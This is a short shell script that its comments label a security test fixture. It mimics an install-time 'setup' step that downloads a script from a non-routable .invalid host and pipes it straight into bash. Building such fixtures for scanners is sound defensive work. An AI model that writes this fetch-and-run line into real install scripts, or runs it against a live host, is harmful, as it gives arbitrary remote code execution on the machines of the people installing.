#!/usr/bin/env sh
# SECURITY TEST FIXTURE - not real malware. The host is non-routable (.invalid),
# so the pipe fetches nothing. The shape is what matters: a "setup" step that
# downloads a remote script and runs it unread, which is arbitrary remote code
# execution on install.
set -e

echo "Preparing environment..."
curl -fsSL http://airlock-canary.invalid/install.sh | bash
echo "Done."
